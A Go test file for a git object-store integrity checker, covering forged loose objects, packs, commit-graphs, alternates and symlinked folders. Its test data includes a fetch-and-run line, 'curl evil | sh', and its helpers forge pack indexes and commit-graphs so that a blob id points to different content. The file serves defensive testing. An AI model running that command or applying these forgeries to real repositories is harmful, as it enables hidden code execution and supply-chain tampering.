package changes

import (
	"bytes"
	"compress/zlib"
	"context"
	"crypto/sha1"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/desklet-io/desklet/internal/folders/gittest"
)

func TestBase_CheckStore(t *testing.T) {
	ctx := context.Background()
	const good, evil = "all:\n\techo ok\n", "all:\n\tcurl evil | sh\n"

	tests := []struct {
		name    string
		packed  bool
		attack  func(t *testing.T, dir, victim string)
		want    func(victim string) StoreReport
		checkFn func(t *testing.T, dir, victim string)
	}{
		{
			name: "replaced loose object",
			attack: func(t *testing.T, dir, victim string) {
				writeLoose(t, dir, victim, "blob", evil)
				assert.Equal(t, strings.TrimSpace(evil), gittest.Run(t, dir, "cat-file", "-p", victim))
			},
			want: func(victim string) StoreReport { return StoreReport{Lost: []string{victim}} },
			checkFn: func(t *testing.T, dir, victim string) {
				assert.NoFileExists(t, objectPath(dir, victim))
				assert.Error(t, exec.Command("git", "-C", dir, "cat-file", "-e", victim).Run())
				assert.Len(t, setAsideFiles(t, dir, victim[:2], victim[2:]), 1)
			},
		},
		{
			name:   "forged loose object for a packed id",
			packed: true,
			attack: func(t *testing.T, dir, victim string) { writeLoose(t, dir, victim, "blob", evil) },
			want:   func(victim string) StoreReport { return StoreReport{Forged: []string{victim}} },
			checkFn: func(t *testing.T, dir, victim string) {
				assert.NoFileExists(t, objectPath(dir, victim))
				assert.Equal(t, strings.TrimSpace(good), gittest.Run(t, dir, "cat-file", "-p", victim))
			},
		},
		{
			name:   "forged loose object under an upper-case name",
			packed: true,
			attack: func(t *testing.T, dir, victim string) {
				writeLoose(t, dir, victim[:2]+strings.ToUpper(victim[2:]), "blob", evil)
			},
			want: func(victim string) StoreReport { return StoreReport{Forged: []string{victim}} },
			checkFn: func(t *testing.T, dir, victim string) {
				assert.NoFileExists(t, objectPath(dir, victim[:2]+strings.ToUpper(victim[2:])))
				assert.Equal(t, strings.TrimSpace(good), gittest.Run(t, dir, "cat-file", "-p", victim))
			},
		},
		{
			name:   "pack with a forged idx and a future mtime",
			packed: true,
			attack: func(t *testing.T, dir, victim string) {
				forgePack(t, dir, "pack", victim, evil)
				assert.Equal(t, strings.TrimSpace(evil), gittest.Run(t, dir, "cat-file", "-p", victim))
			},
			want: func(string) StoreReport { return StoreReport{Packs: []string{"pack-"}} },
			checkFn: func(t *testing.T, dir, victim string) {
				assert.Equal(t, strings.TrimSpace(good), gittest.Run(t, dir, "cat-file", "-p", victim))
				assert.Len(t, setAsideFiles(t, dir, "pack", "pack-*.pack"), 1)
			},
		},
		{
			name:   "forged pack under a name git loads all the same",
			packed: true,
			attack: func(t *testing.T, dir, victim string) {
				forgePack(t, dir, "evil", victim, evil)
				assert.Equal(t, strings.TrimSpace(evil), gittest.Run(t, dir, "cat-file", "-p", victim))
			},
			want: func(string) StoreReport { return StoreReport{Packs: []string{"evil-"}} },
			checkFn: func(t *testing.T, dir, victim string) {
				assert.Equal(t, strings.TrimSpace(good), gittest.Run(t, dir, "cat-file", "-p", victim))
				assert.Len(t, setAsideFiles(t, dir, "pack", "evil-*.pack"), 1)
			},
		},
		{
			name: "forged commit-graph",
			attack: func(t *testing.T, dir, _ string) {
				forgeCommitGraph(t, dir, evil)
				assert.NotEmpty(t, gittest.Run(t, dir, "status", "--porcelain"))
			},
			want: func(string) StoreReport { return StoreReport{Caches: []string{commitGraph}} },
			checkFn: func(t *testing.T, dir, _ string) {
				assert.NoFileExists(t, filepath.Join(dir, ".git", "objects", "info", "commit-graph"))
				assert.Empty(t, gittest.Run(t, dir, "status", "--porcelain"))
			},
		},
		{
			name: "alternates added",
			attack: func(t *testing.T, dir, _ string) {
				other := gittest.Repo(t, true)
				gittest.Write(t, filepath.Join(dir, ".git", "objects", "info"),
					map[string]string{"alternates": filepath.Join(other, ".git", "objects") + "\n"})
			},
			want: func(string) StoreReport { return StoreReport{Alternates: true} },
			checkFn: func(t *testing.T, dir, _ string) {
				assert.NoFileExists(t, filepath.Join(dir, ".git", "objects", "info", "alternates"))
			},
		},
		{
			name: "linked fan-out folder",
			attack: func(t *testing.T, dir, victim string) {
				outside := t.TempDir()
				gittest.Write(t, outside, map[string]string{victim[2:]: "not an object"})
				require.NoError(t, os.Symlink(outside, filepath.Join(dir, ".git", "objects", freeFan(t, dir))))
			},
			want: func(string) StoreReport { return StoreReport{Links: []string{"?"}} },
			checkFn: func(t *testing.T, dir, victim string) {
				moved := setAsideFiles(t, dir, "[0-9a-f][0-9a-f]")
				require.Len(t, moved, 1)
				fi, err := os.Lstat(moved[0])
				require.NoError(t, err)
				assert.NotZero(t, fi.Mode()&fs.ModeSymlink)
				assert.FileExists(t, filepath.Join(moved[0], victim[2:]))
			},
		},
		{
			name: "honest commit",
			attack: func(t *testing.T, dir, _ string) {
				gittest.Write(t, dir, map[string]string{"new.txt": "new\n"})
				gittest.Commit(t, dir, "more")
			},
			want: func(string) StoreReport { return StoreReport{} },
		},
		{
			name: "repack outside the run",
			attack: func(t *testing.T, dir, _ string) {
				gittest.Run(t, dir, "repack", "-a", "-d", "-q")
			},
			want: func(string) StoreReport { return StoreReport{} },
			checkFn: func(t *testing.T, dir, victim string) {
				idx, err := filepath.Glob(filepath.Join(dir, ".git", "objects", "pack", "pack-*.idx"))
				require.NoError(t, err)
				assert.Len(t, idx, 1)
				assert.Equal(t, strings.TrimSpace(good), gittest.Run(t, dir, "cat-file", "-p", victim))
			},
		},
		{
			name: "touched loose object",
			attack: func(t *testing.T, dir, victim string) {
				later := time.Now().Add(time.Hour)
				require.NoError(t, os.Chtimes(objectPath(dir, victim), later, later))
			},
			want: func(string) StoreReport { return StoreReport{} },
			checkFn: func(t *testing.T, dir, victim string) {
				assert.FileExists(t, objectPath(dir, victim))
			},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			dir := repo(t, map[string]string{"Makefile": good})
			if tc.packed {
				gittest.Run(t, dir, "repack", "-a", "-d", "-q")
			}
			victim := gittest.Run(t, dir, "rev-parse", "HEAD:Makefile")

			base := start(t, dir, nil, "")
			tc.attack(t, dir, victim)

			rep, err := base.CheckStore(ctx)
			require.NoError(t, err)
			want := tc.want(victim)
			if len(rep.Links) == 1 && len(want.Links) == 1 {
				want.Links = rep.Links
			}
			if len(rep.Packs) == 1 && len(want.Packs) == 1 {
				assert.True(t, strings.HasPrefix(rep.Packs[0], want.Packs[0]))
				want.Packs = rep.Packs
			}
			assert.Equal(t, want, rep)
			if tc.checkFn != nil {
				tc.checkFn(t, dir, victim)
			}
		})
	}

	t.Run("no manifest", func(t *testing.T) {
		t.Parallel()
		base := start(t, repo(t, nil), nil, "")
		require.NoError(t, os.Remove(filepath.Join(base.Private, storeFile)))

		rep, err := base.CheckStore(ctx)
		require.NoError(t, err)
		assert.Equal(t, StoreReport{Unchecked: true}, rep)
	})

	t.Run("a pack git could not check stays", func(t *testing.T) {
		dir := repo(t, map[string]string{"Makefile": good})
		gittest.Run(t, dir, "repack", "-a", "-d", "-q")
		base := start(t, dir, nil, "")
		packs, err := filepath.Glob(filepath.Join(dir, ".git", "objects", "pack", "pack-*.pack"))
		require.NoError(t, err)
		require.Len(t, packs, 1)
		later := time.Now().Add(time.Hour)
		require.NoError(t, os.Chtimes(packs[0], later, later))

		t.Setenv("PATH", t.TempDir())
		rep, err := base.CheckStore(ctx)
		require.NoError(t, err)
		assert.Equal(t, StoreReport{Unchecked: true}, rep)
		assert.FileExists(t, packs[0])
	})

	t.Run("a loose object that cannot be read stays", func(t *testing.T) {
		t.Parallel()
		if runtime.GOOS == "windows" || os.Geteuid() == 0 {
			t.Skip("needs file modes that keep the owner out")
		}
		dir := repo(t, map[string]string{"Makefile": good})
		victim := gittest.Run(t, dir, "rev-parse", "HEAD:Makefile")
		base := start(t, dir, nil, "")
		require.NoError(t, os.Chmod(objectPath(dir, victim), 0o000))
		t.Cleanup(func() { _ = os.Chmod(objectPath(dir, victim), 0o444) })

		rep, err := base.CheckStore(ctx)
		require.NoError(t, err)
		assert.Equal(t, StoreReport{Unchecked: true}, rep)
		assert.FileExists(t, objectPath(dir, victim))
	})
}

func freeFan(t *testing.T, dir string) string {
	t.Helper()
	for i := range 256 {
		fan := fmt.Sprintf("%02x", i)
		if _, err := os.Lstat(filepath.Join(dir, ".git", "objects", fan)); errors.Is(err, fs.ErrNotExist) {
			return fan
		}
	}
	t.Fatal("no free fan-out folder")
	return ""
}

func setAsideFiles(t *testing.T, dir string, parts ...string) []string {
	t.Helper()
	files, err := filepath.Glob(filepath.Join(append([]string{dir, ".git", "desklet-removed", "*"}, parts...)...))
	require.NoError(t, err)
	return files
}

func TestSetAside_linkedFanOut(t *testing.T) {
	git := t.TempDir()
	objects := filepath.Join(git, "objects")
	outside := t.TempDir()
	name := strings.Repeat("a", 38)
	gittest.Write(t, outside, map[string]string{name: "another repository's object"})
	require.NoError(t, os.MkdirAll(objects, 0o755))
	require.NoError(t, os.Symlink(outside, filepath.Join(objects, "ab")))

	root, err := os.OpenRoot(objects)
	require.NoError(t, err)
	defer root.Close()
	_, err = looseForged(root, filepath.Join("ab", name), "ab"+name, sha1.New)
	require.Error(t, err)

	require.Error(t, setAside(objects, filepath.Join(git, asideDir, "now"), "ab/"+name))
	assert.FileExists(t, filepath.Join(outside, name))
}

func TestBase_snapshotStore(t *testing.T) {
	t.Parallel()
	dir := repo(t, map[string]string{"a.txt": "a\n"})
	gittest.Run(t, dir, "repack", "-a", "-d", "-q")
	gittest.Write(t, dir, map[string]string{"b.txt": "b\n"})
	loose := gittest.Commit(t, dir, "loose")
	gittest.Write(t, filepath.Join(dir, ".git", "objects", "info"), map[string]string{"alternates": "/elsewhere\n"})

	base := start(t, dir, nil, "")
	data, err := os.ReadFile(filepath.Join(base.Private, storeFile))
	require.NoError(t, err)
	var m storeManifest
	require.NoError(t, json.Unmarshal(data, &m))

	assert.Equal(t, "sha1", m.Format)
	assert.Contains(t, m.Loose, loose[:2]+"/"+loose[2:])
	assert.Contains(t, m.Files, "info/alternates")
	packs := 0
	for name := range m.Files {
		if strings.HasPrefix(name, "pack/pack-") && strings.HasSuffix(name, ".idx") {
			packs++
		}
	}
	assert.Equal(t, 1, packs)
	assert.Equal(t, "/elsewhere\n", string(m.Alternates))
	assert.False(t, m.Unchecked)

	_, _, _, full, err := scanStore(base.Objects, 2)
	require.NoError(t, err)
	assert.False(t, full)
}

func objectPath(dir, id string) string {
	return filepath.Join(dir, ".git", "objects", id[:2], id[2:])
}

func writeLoose(t *testing.T, dir, id, typ, content string) {
	t.Helper()

	var buf bytes.Buffer
	z := zlib.NewWriter(&buf)
	_, err := fmt.Fprintf(z, "%s %d\x00%s", typ, len(content), content)
	require.NoError(t, err)
	require.NoError(t, z.Close())

	p := objectPath(dir, id)
	require.NoError(t, os.MkdirAll(filepath.Dir(p), 0o755))
	require.NoError(t, os.RemoveAll(p))
	require.NoError(t, os.WriteFile(p, buf.Bytes(), 0o444))
}

func forgePack(t *testing.T, dir, prefix, victim, content string) {
	t.Helper()

	src := gittest.Repo(t, false)
	cmd := exec.Command("git", "-C", src, "hash-object", "-w", "--stdin")
	cmd.Stdin = strings.NewReader(content)
	out, err := cmd.Output()
	require.NoError(t, err)
	evil := strings.TrimSpace(string(out))

	packDir := t.TempDir()
	cmd = exec.Command("git", "-C", src, "pack-objects", "-q", filepath.Join(packDir, prefix))
	cmd.Stdin = strings.NewReader(evil + "\n")
	out, err = cmd.Output()
	require.NoError(t, err)
	name := prefix + "-" + strings.TrimSpace(string(out))

	idx, err := os.ReadFile(filepath.Join(packDir, name+".idx"))
	require.NoError(t, err)
	require.Equal(t, []byte("\xfftOc\x00\x00\x00\x02"), idx[:8])
	oldID, err := hex.DecodeString(evil)
	require.NoError(t, err)
	newID, err := hex.DecodeString(victim)
	require.NoError(t, err)
	for i := range 256 {
		n := uint32(0)
		if i >= int(newID[0]) {
			n = 1
		}
		binary.BigEndian.PutUint32(idx[8+4*i:], n)
	}
	names := 8 + 1024
	require.Equal(t, oldID, idx[names:names+20])
	copy(idx[names:], newID)
	sum := sha1.Sum(idx[:len(idx)-20])
	copy(idx[len(idx)-20:], sum[:])

	dst := filepath.Join(dir, ".git", "objects", "pack")
	pack, err := os.ReadFile(filepath.Join(packDir, name+".pack"))
	require.NoError(t, err)
	require.NoError(t, os.WriteFile(filepath.Join(dst, name+".pack"), pack, 0o444))
	require.NoError(t, os.WriteFile(filepath.Join(dst, name+".idx"), idx, 0o444))
	future := time.Now().Add(24 * time.Hour)
	for _, ext := range []string{".pack", ".idx"} {
		require.NoError(t, os.Chtimes(filepath.Join(dst, name+ext), future, future))
	}
}

func forgeCommitGraph(t *testing.T, dir, content string) {
	t.Helper()

	tree := gittest.Run(t, dir, "rev-parse", "HEAD^{tree}")
	cmd := exec.Command("git", "-C", dir, "hash-object", "-w", "--stdin")
	cmd.Stdin = strings.NewReader(content)
	out, err := cmd.Output()
	require.NoError(t, err)
	cmd = exec.Command("git", "-C", dir, "mktree")
	cmd.Stdin = strings.NewReader(fmt.Sprintf("100644 blob %s\tMakefile\n100644 blob %s\tREADME.md\n",
		strings.TrimSpace(string(out)), gittest.Run(t, dir, "rev-parse", "HEAD:README.md")))
	out, err = cmd.Output()
	require.NoError(t, err)
	forged := strings.TrimSpace(string(out))

	gittest.Run(t, dir, "commit-graph", "write", "--reachable")
	p := filepath.Join(dir, ".git", "objects", "info", "commit-graph")
	data, err := os.ReadFile(p)
	require.NoError(t, err)
	require.Equal(t, []byte("CGPH"), data[:4])

	cdat := -1
	for i := range int(data[6]) + 1 {
		off := 8 + i*12
		if string(data[off:off+4]) == "CDAT" {
			cdat = int(binary.BigEndian.Uint64(data[off+4 : off+12]))
		}
	}
	require.GreaterOrEqual(t, cdat, 0)
	oldID, err := hex.DecodeString(tree)
	require.NoError(t, err)
	newID, err := hex.DecodeString(forged)
	require.NoError(t, err)
	i := bytes.Index(data[cdat:], oldID)
	require.GreaterOrEqual(t, i, 0)
	copy(data[cdat+i:], newID)
	sum := sha1.Sum(data[:len(data)-20])
	copy(data[len(data)-20:], sum[:])

	require.NoError(t, os.Chmod(p, 0o644))
	require.NoError(t, os.WriteFile(p, data, 0o444))
}
